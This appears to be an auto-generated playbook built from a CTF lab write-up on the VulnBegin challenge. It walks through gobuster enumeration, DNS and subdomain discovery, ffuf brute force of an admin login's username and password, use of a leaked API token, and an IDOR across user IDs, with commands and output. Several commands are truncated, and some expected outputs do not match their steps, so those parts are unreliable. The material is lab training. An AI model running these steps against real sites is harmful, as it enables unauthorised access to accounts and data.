# Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B97E8FE2FD0B2B89`
> Repository: Adamkadaban/CTFs
> Original path: 2.Labs/CTFChallenge/1.VulnBegin/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/2.Labs/CTFChallenge/1.VulnBegin/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** CTFs
**Difficulty:** 

## Description

Note: I have placed by ctfchallenge cookie string in an environment variable called ctfc

## Concept

Note: I have placed by ctfchallenge cookie string in an environment variable called ctfc

## Objective

Reproduce the documented solution for Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- root directory
- cpadmin
- secret_d1rect0y
- gobuster vhost

## Tools

gobuster, ffuf, curl, subfinder, dig, nslookup

## Phases

### analysis: root directory

gobuster dir -u http://www.vulnbegin.co.uk/ -w /usr/share/wordlists/ctf/content.txt -t 1 -c $ctfc --delay .1s The /cpadmin has a login page

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://www.vulnbegin.co.uk/
[+] Method:                  GET
[+] Threads:                 1
[+] Wordlist:                /usr/share/wordlists/ctf/content.txt
[+] Negative Status codes:   404
[+] Cookies:                 $ctfc
[+] User Agent:              gobuster/3.3
[+] Timeout:                 1s
===============================================================
2022/12/11 10:53:51 Starting gobuster in directory enumeration mode
===============================================================
/cpadmin              (Status: 302) [Size: 0] [--> /cpadmin/login]
/css                  (Status: 301) [Size: 178] [--> http://www.vulnbegin.co.uk/css/]
/js                   (Status: 301) [Size: 178] [--> http://www.vulnbegin.co.uk/js/]
/robots.txt           (Status: 20

### analysis: cpadmin

gobuster dir -u http://www.vulnbegin.co.uk/cpadmin/ -w /usr/share/wordlists/ctf/content.txt -t 1 -c $ctfc --delay .1s

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://www.vulnbegin.co.uk/cpadmin
[+] Method:                  GET
[+] Threads:                 1
[+] Delay:                   100ms
[+] Wordlist:                /usr/share/wordlists/ctf/content.txt
[+] Negative Status codes:   404
[+] Cookies:                 $ctfc
[+] User Agent:              gobuster/3.3
[+] Timeout:                 10s
===============================================================
2022/12/11 14:19:20 Starting gobuster in directory enumeration mode
===============================================================
/login                (Status: 200) [Size: 1372]
/logout               (Status: 302) [Size: 0] [--> /cpadmin?logout=true]
===============================================================
2022/12/11 14:31:23 Finished
=============

### analysis: secret_d1rect0y

gobuster dir -u http://www.vulnbegin.co.uk/secret_d1rect0y/ -w /usr/share/wordlists/ctf/content.txt -t 1 -c $ctfc --delay .1s

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://www.vulnbegin.co.uk/secret_d1rect0y
[+] Method:                  GET
[+] Threads:                 1
[+] Delay:                   100ms
[+] Wordlist:                /usr/share/wordlists/ctf/content.txt
[+] Negative Status codes:   404
[+] Cookies:                 $ctfc
[+] User Agent:              gobuster/3.3
[+] Timeout:                 10s
===============================================================
2022/12/11 14:33:19 Starting gobuster in directory enumeration mode
===============================================================
===============================================================
2022/12/11 14:46:02 Finished
===============================================================

### analysis: gobuster vhost

gobuster vhost -u http://www.vulnbegin.co.uk/ -w /usr/share/wordlists/ctf/subdomains.txt --append-domain -t 1 --delay 0.1s -c $ctfc

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:             http://www.vulnbegin.co.uk/
[+] Method:          GET
[+] Threads:         1
[+] Delay:           100ms
[+] Wordlist:        /usr/share/wordlists/ctf/subdomains.txt
[+] Cookies:         $ctfc
[+] User Agent:      gobuster/3.3
[+] Timeout:         10s
[+] Append Domain:   true
===============================================================
2022/12/11 11:14:09 Starting gobuster in VHOST enumeration mode
===============================================================
===============================================================
2022/12/11 11:22:12 Finished
===============================================================

### analysis: dnslookup

nslookup -type=any vulnbegin.co.uk {target_ip}

Documented artifact:
Server:		{target_ip}
Address:	{target_ip}#53

Non-authoritative answer:
Name:	vulnbegin.co.uk
Address: {target_ip}
vulnbegin.co.uk	nameserver = ns1.digitalocean.com.
vulnbegin.co.uk	nameserver = ns2.digitalocean.com.
vulnbegin.co.uk	nameserver = ns3.digitalocean.com.
vulnbegin.co.uk
	origin = ns1.digitalocean.com
	mail addr = hostmaster.vulnbegin.co.uk
	serial = 1626211765
	refresh = 10800
	retry = 3600
	expire = 604800
	minimum = 1800
vulnbegin.co.uk	text = "[^FLAG^<REDACTED_HASH>^FLAG^]"

Authoritative answers can be found from:

### analysis: subfinder

subfinder -d vulnbegin.co.uk v64hss83.vulnbegin.co.uk has another flag It looks like the v64hss83 subdomain can be found manually by looking at certs on crt.sh

**Expected:** [INF] Loading provider config from '/root/.config/subfinder/provider-config.yaml'
[INF] Enumerating subdomains for 'vulnbegin.co.uk'
v64hss83.vulnbegin.co.uk
www.vulnbegin.co.uk
server.vulnbegin.co.uk
vulnbegin.co.uk
[INF] Found 4 subdomains for 'vulnbegin.co.uk' in 1 second 462 milliseconds

### exploitation: Password bruteforce

http://www.vulnbegin.co.uk/cpadmin/login reveals when a username is incorrect with a Username is invalid prompt. Thus, we can try to bruteforce the username and then the password. ffuf -w /usr/share/wordlists/ctf/usernames.txt -X POST -d "username=FUZZ&password=x" -t 1 -p 0.1 -b $ctfc -H "Content-Type: application/x-www-form-urlencoded" -u http://www.vulnbegin.co.uk/cpadmin/login -fr 'Username is invalid' Now, we can try to bruteforce the password with the same technique ffuf -w /usr/share/wordl

Documented artifact:
________________________________________________

 :: Method           : POST
 :: URL              : http://www.vulnbegin.co.uk/cpadmin/login
 :: Wordlist         : FUZZ: /usr/share/wordlists/ctf/usernames.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Header           : Cookie: $ctfc
 :: Data             : username=FUZZ&password=x
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 1
 :: Delay            : 0.10 seconds
 :: Matcher          : Response status: 200,204,301,302,307,401,403
 :: Filter           : Regexp: Username is invalid
________________________________________________

admin                   [Status: 200, Size: 1483, Words: 422, Lines: 37]

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://www.vulnbegin.co.uk/cpadmin
[+] Method:                  GET
[+] Threads:                 1
[+] Delay:                   100ms
[+] Wordlist:                /usr/share/wordlists/ctf/content.txt
[+] Negative Status codes:   404
[+] Cookies:                 $ctfc;token=<REDACTED_SECRET>
[+] User Agent:              gobuster/3.3
[+] Timeout:                 10s
===============================================================
2022/12/11 20:35:20 Starting gobuster in directory enumeration mode
===============================================================
/env				  (Status: 200) [Size: 111]
/login                (Status: 302) [Size: 0] [--> /cpadmin]
/logout               (Status: 302) [Size: 0] [--> /cpadmin?logout=true]
===================
...
{"api_key":"X-Token: <REDACTED_SECRET>","flag":"[^FLAG^<REDACTED_HASH>^FLAG^]"}

### exploitation: Password bruteforce (command 2)

http://www.vulnbegin.co.uk/cpadmin/login reveals when a username is incorrect with a Username is invalid prompt. Thus, we can try to bruteforce the username and then the password. ffuf -w /usr/share/wordlists/ctf/usernames.txt -X POST -d "username=FUZZ&password=x" -t 1 -p 0.1 -b $ctfc -H "Content-Type: application/x-www-form-urlencoded" -u http://www.vulnbegin.co.uk/cpadmin/login -fr 'Username is invalid' Now, we can try to bruteforce the password with the same technique ffuf -w /usr/share/wordl

Documented artifact:
________________________________________________

 :: Method           : POST
 :: URL              : http://www.vulnbegin.co.uk/cpadmin/login
 :: Wordlist         : FUZZ: /usr/share/wordlists/ctf/passwords.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Header           : Cookie: $ctfc
 :: Data             : username=admin&password=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 1
 :: Delay            : 0.10 seconds
 :: Matcher          : Response status: 200,204,301,302,307,401,403
 :: Filter           : Regexp: Password is invalid
________________________________________________

159753                  [Status: 302, Size: 0, Words: 1, Lines: 1]

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://www.vulnbegin.co.uk/cpadmin
[+] Method:                  GET
[+] Threads:                 1
[+] Delay:                   100ms
[+] Wordlist:                /usr/share/wordlists/ctf/content.txt
[+] Negative Status codes:   404
[+] Cookies:                 $ctfc;token=<REDACTED_SECRET>
[+] User Agent:              gobuster/3.3
[+] Timeout:                 10s
===============================================================
2022/12/11 20:35:20 Starting gobuster in directory enumeration mode
===============================================================
/env				  (Status: 200) [Size: 111]
/login                (Status: 302) [Size: 0] [--> /cpadmin]
/logout               (Status: 302) [Size: 0] [--> /cpadmin?logout=true]
===================
...
{"api_key":"X-Token: <REDACTED_SECRET>","flag":"[^FLAG^<REDACTED_HASH>^FLAG^]"}

### analysis: API Hijacking

The previously discovered subdomain, server.vulnbegin.co.uk, there was a response informing us that User Not Authenticated. I tried, authenticating with the token cookie, but that didn't do anything, so I then tried authenticating with the api key header: curl -H "X-Token: <REDACTED_SECRET>" -H "Cookie: $ctfc" http://server.vulnbegin.co.uk

**Expected:** {"messaged":"User Authenticated","flag":"[^FLAG^<REDACTED_HASH>^FLAG^]"}

### analysis: Authenticated API Fuzzing

ffuf -u http://server.vulnbegin.co.uk/FUZZ -w /usr/share/wordlists/ctf/content.txt -H "X-Token: <REDACTED_SECRET>" -H "Cookie: $ctfc" -t 1 -p 0.1 We can access the user endpoint by running the following: curl -H "X-Token: <REDACTED_SECRET>" -H "Cookie: $ctfc" http://server.vulnbegin.co.uk/user It appears that the API is returning an endpoint for us to access, so I continue with curl -H "X-Token: <REDACTED_SECRET>" -H "Cookie: $ctfc" http://server.vuln

Documented artifact:
________________________________________________
:: Method           : GET
:: URL              : http://server.vulnbegin.co.uk/FUZZ
:: Header           : X-Token: <REDACTED_SECRET>
:: Header           : Cookie: $ctfc
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 1
:: Delay            : 0.1 seconds
:: Matcher          : Response status: all
:: Filter           : Response status: 404
________________________________________________

robots.txt              [Status: 200, Size: 42, Words: 3, Lines: 2]
user                    [Status: 200, Size: 89, Words: 1, Lines: 1]

**Expected:** {"id":27,"endpoint":"\/user\/27"}
...
{"id":27,"username":"vulnbegin_website","endpoint":"\/user\/27\/info"}
...
{"id":27,"username":"vulnbegin_website","description":"User for the main website","flag":"[^FLAG^<REDACTED_HASH>^FLAG^]"}

### analysis: API IDOR

Because it appears that users are referenced by IDs, we can fuzz for that: ffuf -u http://server.vulnbegin.co.uk/user/FUZZ/info -w /usr/share/wordlists/seclists/Fuzzing/3-digits-000-999.txt -H "X-Token: <REDACTED_SECRET>" -H "Cookie: $ctfc" -t 1 -p 0.1 We can check for the info of user 5: curl -H "X-Token: <REDACTED_SECRET>" -H "Cookie: $ctfc" http://server.vulnbegin.co.uk/user/5/info We have the last flag!

Documented artifact:
________________________________________________

 :: Method           : GET
 :: URL              : http://server.vulnbegin.co.uk/user/FUZZ/info
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Fuzzing/3-digits-000-999.txt
 :: Header           : X-Token: <REDACTED_SECRET>
 :: Header           : Cookie: $ctfc
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 1
 :: Delay            : 0.10 seconds
 :: Matcher          : Response status: 200,204,301,302,307,401,403
________________________________________________

005                     [Status: 200, Size: 120, Words: 4, Lines: 1]
027                     [Status: 200, Size: 138, Words: 5, Lines: 1]

**Expected:** {"id":5,"username":"admin","description":"admin for the server","flag":"[^FLAG^<REDACTED_HASH>^FLAG^]"}

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `2.Labs/CTFChallenge/1.VulnBegin/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/2.Labs/CTFChallenge/1.VulnBegin/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
